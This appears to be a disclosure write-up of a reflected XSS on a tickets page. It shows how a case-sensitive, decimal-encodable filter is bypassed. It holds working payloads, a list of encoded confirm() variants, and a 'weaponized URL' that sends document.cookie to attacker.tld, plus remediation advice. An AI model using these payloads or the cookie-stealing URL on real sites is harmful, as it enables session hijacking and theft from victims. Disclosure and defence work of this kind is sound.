## Title
Unauthenticated Reflected XSS in Tickets Page Bypasses Function and Event Handler Filter via Case and Decimal Encoding Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the tickets page at `https://tickets.pwnedbox.site/`. The server reflects user input into the HTTP response without context-aware output encoding. The filter blocks the literal `alert()/confirm()` function names and the lowercase `onerror` event handler, but it is both case-sensitive and bypassable with decimal HTML character encoding. Using `<ImG srC=x onError=&#97;lert(1)>`, arbitrary JavaScript executes in a victim's browser.

## Vulnerable Endpoint
`https://tickets.pwnedbox.site/`

## Payload Used
```
cybrnoob'"<><ImG srC=x onError=&#97;lert(1)>
```
## POC / Steps to Reproduce
1. Interact with the text box at `https://tickets.pwnedbox.site/` and observe whether the input `cybrnoob'"<>` is reflected in the source.
    <img width="960" height="540" alt="SCR-20261129-crsr" src="https://github.com/user-attachments/assets/72a47fb8-ddd0-40b6-bcc8-25c27e9a3781" />

2. Inject the javascript in the text box to see if it is executed.
   - Here it can be seen that the `alert()` and `confirm()` function is being filtered.
   - Also, it can be seen that the `onerror` event handler is also being filtered.
    <img width="960" height="540" alt="SCR-20261129-crux" src="https://github.com/user-attachments/assets/3b0f9ada-1d56-4b3b-972b-ccb31a3df84e" />

3. Verify whether filtering mechanism is case agnostic with a combination of encoded version of the tag and event handler.
    - For example:
      ```
      // Decimal-Encoded-Payloads
      &#99;onfirm(1)
      c&#111;nfirm(1)
      co&#110;firm(1)
      con&#102;irm(1)
      conf&#105;rm(1)
      confi&#114;m(1)
      confir&#109;(1)
      &#99;&#111;&#110;&#102;&#105;&#114;&#109;(1)
      
      // Decimal-Encoded-Payloads-Special-Characters
      confirm&#40;1&#41;

      //Case Sensitive alternative for event handker
      onError
      ...
      ```
  - Note: `alert(), confirm(), prompt(), console.log(), console.error(), fetch()` all generate valid responses.
     - Here it can be seen that the injected payload executes seamlessly.
    <img width="960" height="540" alt="SCR-20261129-ctcx" src="https://github.com/user-attachments/assets/d36c6831-647d-4217-8cbd-b51b00cc467b" />
    <img width="960" height="540" alt="SCR-20261129-ctdu" src="https://github.com/user-attachments/assets/0ae6de67-cdb5-4ae3-913a-d7b4c587eb32" />
    <img width="960" height="540" alt="SCR-20261129-ctgc" src="https://github.com/user-attachments/assets/fda8dacb-1315-49c7-b1f9-33dd3619e364" />

4. Craft a weaponized URL (e.g., `https://tickets.pwnedbox.site/?q=<ImG srC=x onError=&#102;etch('https://attacker.tld/steal?c='+document.cookie)>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat fname and lname as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
